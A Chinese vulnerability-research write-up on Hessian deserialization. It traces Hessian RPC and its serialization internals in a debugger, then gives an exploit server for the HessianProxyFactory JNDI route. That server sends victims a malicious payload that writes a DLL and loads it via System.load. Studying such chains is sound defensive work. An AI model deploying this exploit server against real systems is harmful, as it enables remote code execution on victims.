---
title: "Hessian反序列化集合"
slug: qbwfv3fk1zxxair3
doc_id: 268076079
category: "漏洞研究"
path: "漏洞研究 / 组件 / hessian"
created: 2026-05-01 04:50
updated: 2026-05-02 06:49
words: 16984
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/qbwfv3fk1zxxair3
---
**Hessian** 是一种轻量级的**二进制 RPC（远程过程调用）协议**。不同于 JSON 或 XML 等文本协议，Hessian 将对象转换为字节流，体积更小，传输更快。

# Hessian基础使用
## 依赖
```plain
<dependencies>
        <dependency>
            <groupId>com.caucho</groupId>
            <artifactId>hessian</artifactId>
            <version>4.0.66</version>
        </dependency>
        <dependency>
            <groupId>javax.servlet</groupId>
            <artifactId>javax.servlet-api</artifactId>
            <version>4.0.1</version>
        </dependency>
    </dependencies>
```



**定义一个远程方法调用的接口**

```plain
public interface Service {
    String getTime();
}
```

**定义接口的实现类**

```plain
import com.caucho.hessian.server.HessianServlet;

import javax.servlet.annotation.WebServlet;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;

@WebServlet(name="hessian", value = "/hessian")
public class ServiceImpl extends HessianServlet implements Service {
    @Override
    public String getTime() {
        return LocalDateTime.now().format(DateTimeFormatter.ofPattern("yyyy-MM-dd HH:mm:ss"));
    }
}
```

**定义客户端**

```plain
import com.caucho.hessian.client.HessianProxyFactory;
import moon5.fun.HessianProxy.server.Service;

public class HessianClient {
    public static void main(String[] args) throws Exception {
        String url = "http://localhost:8081/hessian";
        HessianProxyFactory factory = new HessianProxyFactory();
        Service service = (Service) factory.create(Service.class, url);
        System.out.println(service.getTime());

    }
}
```

**启动服务端**

```plain
<dependency>
    <groupId>org.eclipse.jetty</groupId>
    <artifactId>jetty-servlet</artifactId>
    <version>9.4.44.v20210927</version>
</dependency>
```

```plain
import org.eclipse.jetty.server.Server;
import org.eclipse.jetty.servlet.ServletContextHandler;
import org.eclipse.jetty.servlet.ServletHolder;

public class HessianServer {
    public static void main(String[] args) throws Exception {
        Server server = new Server(8081);
        ServletContextHandler context = new ServletContextHandler(ServletContextHandler.SESSIONS);
        context.setContextPath("/");
        server.setHandler(context);
        ServletHolder holder = new ServletHolder(new ServiceImpl());
        context.addServlet(holder, "/hessian");
        System.out.println("Hessian 服务端已启动:");
        server.start();
        server.join();
    }
}
```



**运行客户端**

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777702829673-983067da-1bd3-47b2-9d4a-10015e30dc02.png)



## 远程调用过程分析
### Client
客户端通过HessianProxy动态代理去调用远程接口的方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777702969007-b14fca95-fc3a-42d1-9ba8-440d65eb82e9.png)

在方法调用处下断点，开始调试

进入com.caucho.hessian.client.HessianProxy#invoke

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777703057121-cb80e53e-ff2c-4647-8aaa-fc90d64d448a.png)

首先获取方法名和参数类型，以及对equals和hashCode的特殊处理

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777703138115-bb19899a-ea18-430e-bca8-1c4e1388905e.png)

通过com.caucho.hessian.client.HessianProxy#sendRequest方法向Server发送请求，包含方法名和参数，返回连接对象

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777703240716-99fcb900-458c-493e-83c7-8d96f691e58a.png)

通过com.caucho.hessian.client.HessianProxy#getInputStream方法获取远程调用方法的执行结果

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777703409025-16fdf7be-ac24-43ac-bdcc-4a7a2241d131.png)

根据返回的Code，调用不同的读取逻辑

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777703531235-879e5faa-38b9-49a3-a604-ce69356542f6.png)

### Server
`HessianSkeleton`是Server端的核心类，从输入流中反序列化出Client端调用的方法和参数，对Server端服务进行调用并返回结果。  

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777703554809-438c9143-35fc-4c7d-885a-0987c784da8c.png)

从被调用的方法处开始调试，注意调试的Server端，不是Client

跟踪方法调用栈，从com.caucho.hessian.server.HessianServlet#service开始调试

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777703769904-dc6cc838-0d55-404e-87cb-0fe9c7f2f922.png)

这里就是Hessian处理请求的相关逻辑

+ Hessian仅支持POST，不符则返回500状态码

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777703898171-05c662a0-ca1d-4670-9fcc-97b8e20c73a8.png)

+ 会获取请求中的id或者ejbid参数（可以导致调用不同的实体 Beans）作为objectId

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777703915800-3e2eb625-7ed5-438a-bd53-8bde47013f0d.png)

+ 最后返回ContentType为`x-application/hessian`的响应

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777703928306-c59e8cfd-a399-483f-8cbf-3379340567ee.png)

跟进invoke方法

根据objectId调用具体的invoke

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777704025209-4fca44f9-d9af-450d-89d4-e27ad2ac1179.png)

进入com.caucho.hessian.server.HessianSkeleton#invoke(java.io.InputStream, java.io.OutputStream, com.caucho.hessian.io.SerializerFactory)

HessianSkeleton是Hessian的服务端的核心，简单总结来说：HessianSkeleton根据客户端请求的链接，获取到需要执行的接口及实现类，对客户端发送过来的二进制数据进行反序列化，获得需要执行的函数及参数值，然后根据函数和参数值执行具体的函数，接下来对执行的结果进行序列化然后通过连接返回给客户端。

+ 读取协议头
+ 根据协议头使用对应的输入输出流（适应hessian/hessian2混用）

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777704145246-8abe89ff-301e-454d-8d5e-5681e9387046.png)

+ 输入输出流设置序列化工厂类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777704164221-d4006eb8-12a2-4326-9026-85ffafb88e61.png)

紧接着com.caucho.hessian.server.HessianSkeleton#invoke(java.lang.Object, com.caucho.hessian.io.AbstractHessianInput, com.caucho.hessian.io.AbstractHessianOutput)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777704253728-8e7c836c-72e0-45cb-8725-c89333c0e9da.png)

这里就是Hessian最终的远程方法调用处，通过<font style="color:#080808;background-color:#ffffff;">method.invoke(service, values)调用指定的方法，返回方法的执行结果</font>

<font style="color:#080808;background-color:#ffffff;">在方法调用之前会进行反序列化，将客户端传入的数据进行还原</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777704552087-cdbdc7a9-d405-48f9-b31d-036fcf2644d8.png)

此处最终会触发Hessian内部的反序列化逻辑和漏洞。

# 序列化和反序列化逻辑
## Hessian1
### 序列化逻辑
编写一个POJO类

```plain
package moon5.fun;

public class Person {
    private int id;
    private String name;

    public Person() {
    }

    public Person(int id, String name) {
        this.id = id;
        this.name = name;
    }
}

```

编写测试类

```plain
public class HessianTest {
    public static void main(String[] args) throws Exception {

        Person moon = new Person(1, "moon");

        //序列化
        byte[] bytes = hessianSer(moon);

    }

    private static byte[] hessianSer(Object obj) throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        HessianOutput out = new HessianOutput(bos);
        SerializerFactory serializerFactory = out.getSerializerFactory();
        serializerFactory.setAllowNonSerializable(true);
        out.setSerializerFactory(serializerFactory);
        out.writeObject(obj);
        out.flush();
        byte[] bytes = bos.toByteArray();
        out.close();
        return bytes;
    }

}
```

开始调试分析，在writeObject处下断点，步入进去

判断序列化对象是否为null，不为null就根据序列化对象的class去获取序列化器，步入getSerializer方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777631038969-b6bde399-577b-460c-955e-7befc5598d1a.png)

<font style="color:rgb(80, 80, 92);">优先从缓存Map中搜索是否有当前Class对应的序列化器，有的话直接返回。没有的话，调用loadSerializer，根据类型获取对应的序列化器，然后put进缓存Map中，方便下次直接取。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777631380840-f4449364-9ee3-4c21-abad-2f323cc5ebdb.png)

<font style="color:rgb(80, 80, 92);">步入loadSerializer方法</font>

<font style="color:rgb(80, 80, 92);">会根据类名获取序列化器</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777631514130-ddda1f06-a8f8-4b7d-a13c-58cce39e1ac7.png)

<font style="color:rgb(80, 80, 92);">步入进去，看看怎么获取的</font>

<font style="color:rgb(80, 80, 92);">会从缓存Map中获取，Map中已经有了39个基础类</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777631768472-ff720e3a-0648-4cde-baaf-1520b81bca76.png)

因为Map中没有我们传入的序列化类名，所以返回null

继续往下走，此处会再次尝试获取序列化器，获取的是自定义序列化器

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777631918719-94f64358-ed44-43e9-8795-27b55388cf20.png)

步入进去

依旧先尝试从缓存中获取

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777632008581-6b5401fc-fa01-4097-9286-83d29297bdf4.png)

这里会尝试获取<font style="color:rgb(80, 80, 92);">XXXXHessianSerializer，说明Hessian也是可以自定义序列化逻辑的。</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777632112579-4add92ec-40f7-4315-83e4-13f3325700e9.png)

返回SerializerFactory，下面是一堆if，根据class的类型调用不同的序列化器，我们传入的自定义类最终会调用<font style="color:rgb(80, 80, 92);">getDefaultSerializer</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777632374216-2c2f2e46-ce87-400d-a79c-57cff416b0f4.png)

步入

<font style="color:rgb(80, 80, 92);">先判断是否设置默认的序列化器，一般是没设置的。然后判断类是否实现Serializable接口，或是设置了_isAllowNonSerializable，这就是为什么一开始序列化时要手动设置工厂，这样能解除序列化限制，从而增加能够利用的类。最终，在默认情况下，会走到392行，create一个UnsafeSerializer。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777632387888-8410a3a6-95f0-4a7a-87f1-89446dfb1a50.png)

步入<font style="color:#080808;background-color:#ffffff;">UnsafeSerializer.create(cl)</font>

<font style="color:#080808;background-color:#ffffff;">这里会根据不同的class获取缓存中不同的UnsafeSerializer</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777633577305-6d4d375e-ad22-4495-a15e-99526386b93f.png)

<font style="color:#080808;background-color:#ffffff;">new UnsafeSerializer(cl)处步入到构造方法中</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777633727993-077c9771-9b08-4a0d-9e73-9f62e13bdd6f.png)

继续步入到introspect方法中

留意这个方法，<font style="color:rgb(80, 80, 92);">这个方法名比较特殊，有一个类叫java.beans.Introspector，专门用于“内省”，即获取JavaBean的公开属性和方法。</font>

<font style="color:rgb(80, 80, 92);">这里会获取所有的类属性。124行处，会判断属性修饰符，如果是transient或者static的，则不会参与序列化流程。这就是为什么说，transient或者static属性在gadget中不能使用，最经典的就是TemplatesImpl里面的_tfactory。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777633851530-5b55ecc8-c001-4c7b-b976-0a155f75394d.png)

最终获取属性的序列化器

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777633909085-671a70f5-e496-4a34-a052-e6d0a1008664.png)

获取到序列化器后，开始序列化

F8到HessianOutput类的writeObject方法中

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777634132754-d601ff1b-5dca-4e02-b653-97af9b0e4590.png)步入进去![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777634182451-e79403ec-95d7-4b90-8145-f7708bb7ff6d.png)

这里会写写入开头固定的字节Mt，可以看出，<font style="color:rgb(80, 80, 92);">HessianOutput默认将自定义对象当作Map来序列化</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777634502127-76a9de90-e8c1-468d-ae45-5391aa391ef0.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777634488227-0a4605f6-3681-46b8-9f15-ebde4ebcdea9.png)

并且writeObjectBegin始终返回-2，代表使用hessian1进行序列化

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777634591556-3b3f701c-3b26-43a9-ad21-f66603ac20cc.png)

步入<font style="color:#080808;background-color:#ffffff;">writeObject10</font>

<font style="color:rgb(80, 80, 92);">这里依次写入每个属性的名称和值，最后写入Map结束符。</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777634619198-a48e740d-d779-4d89-9462-ce5e95b56537.png)<font style="color:rgb(80, 80, 92);">以上就是HessianOutput序列化自定义对象的过程。</font>

<font style="color:rgb(80, 80, 92);"></font>

### <font style="color:rgb(80, 80, 92);">反序列化逻辑</font>
编写反序列化测试方法

```plain
    private static void hessianDeser(byte[] bytes) throws Exception {
        HessianInput hi = new HessianInput(new ByteArrayInputStream(bytes));
        SerializerFactory serializerFactory = hi.getSerializerFactory();
        serializerFactory.setAllowNonSerializable(true);
        hi.setSerializerFactory(serializerFactory);
        hi.readObject();
    }
```

readObject处开始调试，步入进去

这里会根据序列化数据第一个字节进入不同的case

<font style="color:rgb(80, 80, 92);">因为自定义对象和Map对象默认写入的第一个字节都是M，所以进入M对应的case。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777687580466-636ed081-1063-4d34-bb9d-0f16dc7c591c.png)

步入readMap方法

先获取反序列化器

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777687741275-35f8945b-2e38-4a0c-91a3-1eb15bdb6ca4.png)

获取反序列化器的逻辑和之前几乎是一样的

唯一区别这里最终获取的是<font style="color:rgb(80, 80, 92);">UnsafeDeserializer，看一下它的构造方法</font>

<font style="color:rgb(80, 80, 92);">通过反射获取类的属性，把属性名和对应的反序列化器放到fieldMap里备用。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777688154521-573ea701-72cf-4396-81e4-600b2aa6beb5.png)

回到readMap

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777688301984-79dd7c53-083c-46a9-ad17-f2a6f512f660.png)

步入

调用instantiate方法直接实例化对象

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777688377674-1c89c0e8-2180-448f-b327-d0fdf3737a7f.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777688369340-d161cf37-3791-445d-989c-381f783fb144.png)

通过readMap反序列化还原key的各个属性

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777688428485-8b6a3240-722d-4c55-bfa4-3b91c0a00e1b.png)

<font style="color:rgb(80, 80, 92);">这里也能看出是把自定义对象当作Map来还原的。先取出属性名，然后从filedMap取出对应反序列化器，然后deser.deserialize反序列化值，也是通过Unsafe方法根据偏移量直接还原。同时，这里也是可以重新resolve方法，来执行一些自定义操作。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777688515671-6ad1d50c-91cf-4e29-89ff-bfb8b0822cdb.png)

到此为止是反序列化自定义对象的逻辑，在之前我们看到Hessian对HashMap有个不同的处理逻辑，我们回过头来分析一下![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777688621939-ae34d9f0-1631-40ba-8a91-67a6edc6849e.png)

这里会进入第三个if

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777688711284-6c0396ec-bca7-4f4b-a268-1147ee573339.png)

最终会调用map.put

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777688852624-45320e7a-4b60-4875-8d16-e2eeee77aed2.png)

这里就是我们反序列化的入口，根据传入的Map类型决定了后续的利用链



## Hessian2
### 序列化逻辑
将测试类中的HessianOutput改成Hessian2Output

```plain
Hessian2Output out = new Hessian2Output(bos);
```

开始调试

依旧先获取序列化器，步入![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777689202577-562befda-98b6-4ead-80a4-5439a23ce84e.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777689222052-244126bc-29d0-4bfe-8db1-5eaa6b47ef7d.png)

这里最终还是会调用到com.caucho.hessian.io.SerializerFactory#getSerializer![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777689300478-fe1acb0a-054a-472a-8a2f-07705e387103.png)

逻辑和之前是一样的

回到com.caucho.hessian.io.Serializer#writeObject

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777689388333-ac636915-a2dc-47dd-b3b0-d733ae7a0613.png)

这里的com.caucho.hessian.io.AbstractHessianOutput#writeObjectBegin会有所不同

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777689409660-68bc6f42-0566-4366-b06d-5cb6955d33b7.png)

+ <font style="color:rgb(80, 80, 92);">如果这个类名（type）</font>**<font style="color:rgb(80, 80, 92);">之前发过</font>**<font style="color:rgb(80, 80, 92);">，就只发一个整数编号（引用 ID），省流量。</font>
+ <font style="color:rgb(80, 80, 92);">如果这个类名</font>**<font style="color:rgb(80, 80, 92);">第一次出现</font>**<font style="color:rgb(80, 80, 92);">，就发一个标记 C 加上完整的类名字符串。</font>

<font style="color:rgb(80, 80, 92);">这里自定义类默认情况下会在601行写入第一个字节C，最后返回-1，</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777689484562-1c0b4c36-8be3-4c39-a43b-f87619ef0e67.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777689576365-f38cfbc1-4c7e-4571-b294-49374c24a010.png)

进入Hessian2的序列化逻辑

这里会先写入属性数量和属性名，而属性值会在com.caucho.hessian.io.UnsafeSerializer#writeInstance中写入

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777689630781-737f8250-af5e-4465-8439-91f0d65433e1.png)



### 反序列化逻辑
也是通过switch判断类型，只不过这里第一个字节是C

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777689963811-7c9dfca8-1780-4e1c-9581-872cdf9ba496.png)

先获取属性名和属性数量，获取反序列化器，获取反序列化器的逻辑和之前是一样的，之后开始还原属性，但不设置值

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777690152976-9418d836-d2d9-411f-addf-4947bfd1271e.png)<font style="color:rgb(80, 80, 92);">最后会把还原好的属性通过ObjectDefinition进行包装，并put进_classDefs。</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777690238676-892a1163-e5ce-40f8-93cb-61bbb636e504.png)

步入com.caucho.hessian.io.Hessian2Input#readObject()

这里的逻辑和hessian1很类似，区别在于hessian2中自定义对象不会被当做Map了

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777690314261-3ab7c221-8487-49d5-ba0b-4f4150dcd8c3.png)

我们来看HashMap的反序列化处理

HashMap进入的H分支

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777690423450-3374b84f-35b5-4f70-ae14-1023e4507ef9.png)

最终依旧走到map.put

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777690476819-a52bb9cd-fc8b-43b8-b945-a45094bf30e7.png)



# 利用链总结
分析一下hessian各个利用链的部分原理和利用手法

## HessianProxyFactory
在高版本JDK的JNDI绕过中，我们通常都会利用到本地工厂类，也就是ObjectFactory，将JNDI转换成JDBC连接，从而加载我们的远程恶意类。

在Hessian中也有一个实现了ObjectFactory的类：com.caucho.hessian.client.HessianProxyFactory

在获取实现类的时候会去创建一个动态代理

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777691201885-689431db-b31b-43a6-b49e-53f5a9b7786f.png)

在这个动态代理中允许我们设置一个URL

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777691223196-748a2109-8f52-46eb-bf57-5f6e2fb1db79.png)

有Proxy就有invoke

在com.caucho.hessian.client.HessianProxy的invoke中会向我们设置的URL请求hessian序列化数据，之后调用Hessian反序列化，最终走到Map.put触发漏洞

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1777691475772-874e335f-9de1-4989-936a-c2030ace07c6.png)

### EXP
后续药更换利用链只需要更改利用链那部分的逻辑生成不同的字节码就可以了

```plain
package com.test.gadget.jndi;

import com.caucho.hessian.io.Hessian2Input;
import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpHandler;
import com.sun.net.httpserver.HttpServer;
import com.test.gadget.HashMap_ProxyLazyValue;
import tools.IOTools;

import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetSocketAddress;


/**
 * 利用链为写 dll/so ，然后 System.load
 */
public class HessianServer implements Runnable{
    public static void main(String[] args) throws Exception {
        start(8076);
    }

    public static void start(int port) throws Exception {
        HttpServer server = HttpServer.create(new InetSocketAddress("0.0.0.0", port), 0);

        server.createContext("/hessian", new ExploitHandler());

        server.start();
        System.out.println("[+] Hessian Exploit Server started on port " + port);
    }

    @Override
    public void run() {
        try {
            start(8076);
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }

    static class ExploitHandler implements HttpHandler {
        @Override
        public void handle(HttpExchange exchange) throws IOException {
            System.out.println("\n[*] Received Hessian request from victim!");

            // 读取请求 (用于调试)
            InputStream is = exchange.getRequestBody();
            Hessian2Input input = new Hessian2Input(is);

            try {
                // Hessian 调用格式
                String method = input.readMethod();
                System.out.println("    Method: " + method);

                // 读取参数 (如果有)
                int argCount = input.readMethodArgLength();
                System.out.println("    Arg count: " + argCount);

                for (int i = 0; i < argCount; i++) {
                    Object arg = input.readObject();
                    System.out.println("    Arg[" + i + "]: " + arg);
                }

            } catch (Exception e) {
                System.out.println("    (Error reading request: " + e.getMessage() + ")");
            }

            // 利用链
            byte[] bytes = IOTools.readFile("dynamic.dll");
            String filename = "D:/1tmp/111.dll";
            byte[] body = null;
            try {
                body = (byte[]) HashMap_ProxyLazyValue.writeAndLoadLib(filename, bytes);
            } catch (Exception e) {
                throw new RuntimeException(e);
            }
            System.out.println("[+] Sending Hessian payload...");

            byte[] header = "HabF".getBytes();

            byte[] payload = new byte[header.length + body.length];

            System.arraycopy(header, 0, payload, 0, header.length);
            System.arraycopy(body, 0, payload, header.length, body.length);

            // 设置响应头
            exchange.sendResponseHeaders(200, payload.length);

            // 返回恶意 payload
            OutputStream os = exchange.getResponseBody();
            os.write(payload);

            System.out.println("[+] Payload sent!");
        }
    }
}
```
